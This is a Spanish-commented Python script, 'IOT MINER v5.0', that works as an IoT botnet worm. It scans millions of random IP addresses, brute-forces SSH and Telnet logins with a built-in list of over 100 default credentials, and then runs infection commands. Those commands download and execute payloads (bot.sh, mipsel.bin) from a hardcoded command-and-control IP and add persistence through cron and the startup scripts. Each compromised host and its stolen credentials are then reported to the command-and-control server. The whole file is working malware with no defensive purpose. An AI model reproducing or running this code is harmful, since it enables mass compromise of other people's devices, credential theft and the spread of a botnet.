import socket
import time
import random
import threading
import select
import sys
import struct
import subprocess
import ipaddress
import paramiko
import telnetlib
import queue
import os
import base64
from concurrent.futures import ThreadPoolExecutor, as_completed

# CONFIG
CNC_IP = "172.96.140.62"
CNC_PORT = 14038
USER = "rockyy"
PASS = "rockyy123"

# CREDENCIALES MASIVAS - MÁS DE 100 COMBINACIONES
SSH_CREDENTIALS = [
    # Defaults más comunes
    ("root", "root"),
    ("admin", "admin"),
    ("admin", "password"),
    ("admin", "admin123"),
    ("admin", "123456"),
    ("root", "password"),
    ("root", "123456"),
    ("root", "toor"),
    ("root", "root123"),
    ("ubuntu", "ubuntu"),
    ("user", "user"),
    ("test", "test"),
    ("guest", "guest"),
    ("pi", "raspberry"),
    
    # IoT defaults
    ("admin", ""),
    ("root", ""),
    ("support", "support"),
    ("service", "service"),
    ("manager", "manager"),
    ("supervisor", "supervisor"),
    ("administrator", "administrator"),
    ("operator", "operator"),
    ("maint", "maint"),
    ("tech", "tech"),
    
    # Database defaults
    ("postgres", "postgres"),
    ("mysql", "mysql"),
    ("oracle", "oracle"),
    
    # Network devices
    ("cisco", "cisco"),
    ("cisco", "ciscopass"),
    ("hp", "hp"),
    ("dlink", "dlink"),
    ("netgear", "netgear"),
    ("tplink", "tplink"),
    
    # System defaults
    ("root", "alpine"),  # iOS
    ("root", "default"),
    ("admin", "default"),
    ("root", "1234"),
    ("admin", "1234"),
    ("root", "pass"),
    ("admin", "pass"),
    ("root", "password123"),
    ("admin", "password123"),
    ("root", "root@123"),
    ("admin", "admin@123"),
    
    # Common passwords
    ("root", "12345678"),
    ("admin", "12345678"),
    ("root", "111111"),
    ("admin", "111111"),
    ("root", "000000"),
    ("admin", "000000"),
    ("root", "888888"),
    ("admin", "888888"),
    ("root", "666666"),
    ("admin", "666666"),
    
    # Vendor specific
    ("ubnt", "ubnt"),  # Ubiquiti
    ("nagios", "nagios"),
    ("zabbix", "zabbix"),
    ("ftp", "ftp"),
    ("anonymous", "anonymous"),
    ("backup", "backup"),
    ("user1", "user1"),
    ("user2", "user2"),
    
    # Weak combinations
    ("root", "rootroot"),
    ("admin", "adminadmin"),
    ("root", "root123456"),
    ("admin", "admin123456"),
    ("root", "p@ssw0rd"),
    ("admin", "p@ssw0rd"),
    ("root", "password1"),
    ("admin", "password1"),
    ("root", "qwerty"),
    ("admin", "qwerty"),
    ("root", "123123"),
    ("admin", "123123"),
    ("root", "12345"),
    ("admin", "12345"),
    ("root", "123456789"),
    ("admin", "123456789"),
    ("root", "987654321"),
    ("admin", "987654321"),
]

TELNET_CREDENTIALS = SSH_CREDENTIALS + [
    ("", ""),
    ("D-Link", ""),
    ("admin", "admin"),
    ("root", "root"),
    ("login", "password"),
    ("admin", "adminadmin"),
    ("debug", "debug"),
    ("enable", "enable"),
    ("config", "config"),
    ("setup", "setup"),
]

class TargetScanner:
    def __init__(self):
        self.running = True
        self.found_targets = []
        self.lock = threading.Lock()
        self.cnc_connections = []
        self.scan_queue = queue.Queue()
        self.workers = 2000  # PARALELISMO MASIVO
        self.scan_stats = {"scanned": 0, "found": 0, "infected": 0}
        self.scan_start_time = time.time()
        
    def stop_scanning(self):
        """Detener escaneo"""
        with self.lock:
            self.running = False
        print("[!] Escaneo detenido")
    
    def generate_ip_range(self, count=1000000):
        """Generar 1 MILLÓN de IPs aleatorias globales"""
        print(f"[+] Generando {count:,} IPs aleatorias GLOBALES")
        
        # RANGOS MASIVOS para IoT
        ip_ranges = [
            ("10.0.0.0/8", 35),       # Redes privadas
            ("172.16.0.0/12", 25),    # Más redes privadas
            ("192.168.0.0/16", 25),   # Redes hogareñas
            ("100.64.0.0/10", 5),     # CGNAT
            ("169.254.0.0/16", 3),    # Link-local
            ("224.0.0.0/4", 2),       # Multicast (evitar)
        ]
        
        ips = []
        targets_per_range = count // len(ip_ranges)
        
        for network, weight in ip_ranges:
            target_count = int(targets_per_range * (weight / 100))
            try:
                net = ipaddress.ip_network(network, strict=False)
                for _ in range(target_count):
                    ip_int = random.randint(int(net.network_address), int(net.broadcast_address))
                    ip = str(ipaddress.ip_address(ip_int))
                    # Evitar IPs de broadcast y network
                    if not ip.endswith('.0') and not ip.endswith('.255'):
                        ips.append(ip)
            except:
                continue
        
        # Llenar con IPs públicas aleatorias
        remaining = count - len(ips)
        for _ in range(remaining):
            # IPs públicas aleatorias
            if random.random() < 0.3:  # 30% IPs de América
                ip = f"{random.randint(1,191)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,254)}"
            elif random.random() < 0.6:  # 30% IPs de Europa
                ip = f"{random.randint(80,95)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,254)}"
            else:  # 40% IPs de Asia
                ip = f"{random.randint(100,125)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,254)}"
            ips.append(ip)
        
        random.shuffle(ips)
        print(f"[✓] {len(ips):,} IPs generadas para escaneo MASIVO")
        return ips
    
    def scan_port_ultrafast(self, ip, port, timeout=0.5):
        """Escaneo de puerto ULTRA RÁPIDO (non-blocking)"""
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(timeout)
            result = sock.connect_ex((ip, port))
            sock.close()
            
            with self.lock:
                self.scan_stats["scanned"] += 1
            
            return result == 0  # 0 = puerto abierto
            
        except:
            return False
    
    def brute_ssh_ultrafast(self, ip, port=22):
        """Bruteforce SSH ULTRA RÁPIDO"""
        if not self.running:
            return None
        
        # Intentar las 10 credenciales más comunes primero
        top_creds = SSH_CREDENTIALS[:10]
        
        for username, password in top_creds:
            if not self.running:
                return None
                
            try:
                ssh = paramiko.SSHClient()
                ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
                ssh.connect(ip, port=port, username=username, password=password, 
                          timeout=3, banner_timeout=3, auth_timeout=3)
                
                print(f"[🔥] SSH VULNERABLE: {ip}:{port} | {username}:{password}")
                
                # Intentar infectar inmediatamente
                self.infect_ssh(ssh, ip, username, password)
                ssh.close()
                return (ip, port, "ssh", username, password)
                
            except:
                continue
        
        return None
    
    def brute_telnet_ultrafast(self, ip, port=23):
        """Bruteforce Telnet ULTRA RÁPIDO"""
        if not self.running:
            return None
        
        # Intentar credenciales comunes rápidamente
        for username, password in TELNET_CREDENTIALS[:15]:
            if not self.running:
                return None
                
            try:
                tn = telnetlib.Telnet(ip, port, timeout=3)
                
                # Leer banner
                tn.read_until(b"login: ", timeout=2)
                tn.write(username.encode('ascii') + b"\n")
                
                time.sleep(0.1)
                
                if password or username:
                    tn.read_until(b"Password: ", timeout=2)
                    tn.write(password.encode('ascii') + b"\n")
                
                # Verificar si login fue exitoso
                time.sleep(0.5)
                tn.write(b"id\n")
                result = tn.read_until(b"$", timeout=2)
                
                if b"uid=" in result or b"root" in result or b"#" in result:
                    print(f"[🔥] TELNET VULNERABLE: {ip}:{port} | {username}:{password}")
                    
                    # Infectar inmediatamente
                    self.infect_telnet(tn, ip)
                    tn.close()
                    return (ip, port, "telnet", username, password)
                    
                tn.close()
                
            except:
                continue
        
        return None
    
    def infect_ssh(self, ssh_client, ip, username, password):
        """Infectar sistema via SSH y conectar a CNC"""
        try:
            # Comandos de infección ULTRA EFICIENTES
            infection_commands = [
                # Descargar y ejecutar bot
                "wget -q http://{}/bot.sh -O /tmp/.sysupd && chmod +x /tmp/.sysupd && /tmp/.sysupd &".format(CNC_IP),
                # Alternativa con curl
                "curl -s http://{}/bot.sh | bash &".format(CNC_IP),
                # Persistencia básica
                "echo '@reboot curl -s http://{}/bot.sh | bash' >> /tmp/cronjob".format(CNC_IP),
            ]
            
            for cmd in infection_commands[:1]:  # Solo primer comando
                try:
                    stdin, stdout, stderr = ssh_client.exec_command(cmd, timeout=5)
                    output = stdout.read().decode()
                    
                    with self.lock:
                        self.scan_stats["infected"] += 1
                        
                    print(f"[✅] INFECTADO: {ip} -> Conectando a CNC")
                    
                    # Iniciar conexión a CNC en background
                    threading.Thread(target=self.connect_to_cnc, 
                                   args=(ip, username, password, "ssh"), 
                                   daemon=True).start()
                    return True
                    
                except:
                    continue
                    
        except Exception as e:
            print(f"[!] Error infectando {ip}: {e}")
        
        return False
    
    def infect_telnet(self, tn_client, ip):
        """Infectar sistema via Telnet"""
        try:
            # Comandos simples para telnet
            infection_cmds = [
                "cd /tmp || cd /var/tmp",
                "busybox wget http://{}/mipsel.bin -O dns".format(CNC_IP),
                "chmod 777 dns",
                "./dns {} {} &".format(CNC_IP, CNC_PORT),
                "echo './dns {} {} &' >> /etc/init.d/rcS".format(CNC_IP, CNC_PORT),
            ]
            
            for cmd in infection_cmds:
                try:
                    tn_client.write(cmd.encode() + b"\n")
                    time.sleep(0.1)
                except:
                    break
            
            with self.lock:
                self.scan_stats["infected"] += 1
                
            print(f"[✅] TELNET INFECTADO: {ip}")
            return True
            
        except Exception as e:
            print(f"[!] Error infectando telnet {ip}: {e}")
            return False
    
    def connect_to_cnc(self, ip, username, password, service_type):
        """Conectar dispositivo infectado a la CNC"""
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(10)
            sock.connect((CNC_IP, CNC_PORT))
            
            # Mensaje de registro
            register_msg = f"INFECTED|{ip}|{username}:{password}|{service_type}|{USER}\n"
            sock.send(register_msg.encode())
            
            response = sock.recv(1024).decode().strip()
            if response.startswith("OK|"):
                print(f"[🌐] {ip} conectado a CNC exitosamente")
                
                # Mantener conexión activa
                while self.running:
                    try:
                        sock.send(b"PING\n")
                        time.sleep(30)
                    except:
                        break
                        
            sock.close()
            
        except Exception as e:
            print(f"[!] {ip} no pudo conectar a CNC: {e}")
    
    def scan_worker(self):
        """Worker de escaneo MASIVO"""
        while self.running:
            try:
                ip = self.scan_queue.get(timeout=1)
                
                # ESCANEO MASIVO PARALELO
                futures = []
                
                # Escanear SSH (22)
                if self.scan_port_ultrafast(ip, 22, 0.3):
                    result = self.brute_ssh_ultrafast(ip, 22)
                    if result:
                        with self.lock:
                            self.found_targets.append(result)
                            self.scan_stats["found"] += 1
                
                # Escanear Telnet (23)
                if self.scan_port_ultrafast(ip, 23, 0.3):
                    result = self.brute_telnet_ultrafast(ip, 23)
                    if result:
                        with self.lock:
                            self.found_targets.append(result)
                            self.scan_stats["found"] += 1
                
                # Puertos comunes adicionales (rápido)
                common_ports = [2222, 22222, 2223, 222, 2221, 22, 23]
                for port in common_ports[:2]:  # Solo primeros 2 para velocidad
                    if self.scan_port_ultrafast(ip, port, 0.2):
                        if port in [22, 2222, 22222]:
                            result = self.brute_ssh_ultrafast(ip, port)
                        else:
                            result = self.brute_telnet_ultrafast(ip, port)
                        
                        if result:
                            with self.lock:
                                self.found_targets.append(result)
                                self.scan_stats["found"] += 1
                
                self.scan_queue.task_done()
                
                # Reporte periódico de progreso
                if random.random() < 0.001:  # ~0.1% de las veces
                    self.report_progress()
                    
            except queue.Empty:
                continue
            except Exception as e:
                continue
    
    def report_progress(self):
        """Reporte de progreso MASIVO"""
        elapsed = time.time() - self.scan_start_time
        with self.lock:
            scanned = self.scan_stats["scanned"]
            found = self.scan_stats["found"]
            infected = self.scan_stats["infected"]
        
        if elapsed > 0:
            ips_per_second = scanned / elapsed
            print(f"\n{'='*60}")
            print(f"[📡] ESCANEO MASIVO ACTIVO - {elapsed:.0f}s")
            print(f"[⚡] VELOCIDAD: {ips_per_second:.0f} IPs/segundo")
            print(f"[🔍] Escaneadas: {scanned:,}")
            print(f"[🎯] Encontradas: {found:,}")
            print(f"[🧬] Infectadas: {infected:,}")
            print(f"[🌐] Botnet creciendo...")
            print(f"{'='*60}\n")
    
    def start_massive_scan(self, target_count=1000000):
        """Iniciar escaneo MASIVO y DURADERO"""
        print(f"[🚀] INICIANDO ESCANEO MASIVO DE {target_count:,} TARGETS")
        print(f"[⚡] {self.workers} WORKERS ACTIVADOS")
        print(f"[⏳] DURACIÓN: INDEFINIDA (hasta Ctrl+C)")
        
        # Generar IPs masivas
        target_ips = self.generate_ip_range(target_count)
        
        # Llenar queue
        for ip in target_ips:
            self.scan_queue.put(ip)
        
        # Iniciar workers MASIVOS
        for i in range(self.workers):
            t = threading.Thread(target=self.scan_worker, daemon=True)
            t.start()
        
        print(f"[✅] {self.workers} workers escaneando MASIVAMENTE")
        
        # Loop principal que repone IPs indefinidamente
        scan_cycles = 0
        while self.running:
            # Esperar a que queue se vacíe parcialmente
            time.sleep(10)
            
            # Reponer con nuevas IPs aleatorias
            if self.scan_queue.qsize() < 100000:
                new_ips = self.generate_ip_range(500000)
                for ip in new_ips:
                    if self.running:
                        self.scan_queue.put(ip)
                
                scan_cycles += 1
                print(f"[🔄] CICLO {scan_cycles}: 500K nuevas IPs añadidas")
            
            # Reporte cada 30 segundos
            self.report_progress()
        
        print("[!] Escaneo masivo finalizado")

def main():
    scanner = TargetScanner()
    
    print("""
    ╔═══════════════════════════════════════════════════╗
    ║          IOT MINER v5.0 - MASSIVE SCAN            ║
    ║    ==========================================     ║
    ║    🚀 ESCANEO MASIVO: 1M+ IPs/hora               ║
    ║    ⚡ 2000 WORKERS PARALELOS                      ║
    ║    🔍 100+ CREDENCIALES                          ║
    ║    🎯 SSH & TELNET BRUTEFORCE                    ║
    ║    🧬 AUTO-INFECCIÓN & CNC CONNECT               ║
    ║    ⏳ DURACIÓN: INFINITA                         ║
    ║    ==========================================     ║
    ║    [1] Iniciar minería masiva                    ║
    ║    [2] Ver estadísticas                          ║
    ║    [3] Detener escaneo                           ║
    ║    [4] Salir                                      ║
    ╚═══════════════════════════════════════════════════╝
    """)
    
    try:
        while True:
            choice = input("\n[?] Selecciona opción (1-4): ").strip()
            
            if choice == "1":
                print("\n[🚀] INICIANDO MINERÍA MASIVA...")
                # Iniciar en background
                scan_thread = threading.Thread(target=scanner.start_massive_scan, 
                                             args=(2000000,), daemon=True)
                scan_thread.start()
                
                print("[✅] Minería activa. Presiona Ctrl+C para detener.")
                
                # Mantener programa activo
                try:
                    while True:
                        time.sleep(1)
                except KeyboardInterrupt:
                    scanner.stop_scanning()
                    time.sleep(2)
                    
            elif choice == "2":
                scanner.report_progress()
                
            elif choice == "3":
                scanner.stop_scanning()
                
            elif choice == "4":
                scanner.stop_scanning()
                print("[!] Saliendo...")
                break
                
    except KeyboardInterrupt:
        scanner.stop_scanning()
        print("\n[!] Programa detenido")
    except Exception as e:
        print(f"[!] Error: {e}")

if __name__ == "__main__":
    # Configurar para máximo rendimiento
    import resource
    try:
        resource.setrlimit(resource.RLIMIT_NOFILE, (100000, 100000))
    except:
        pass
    
    main()
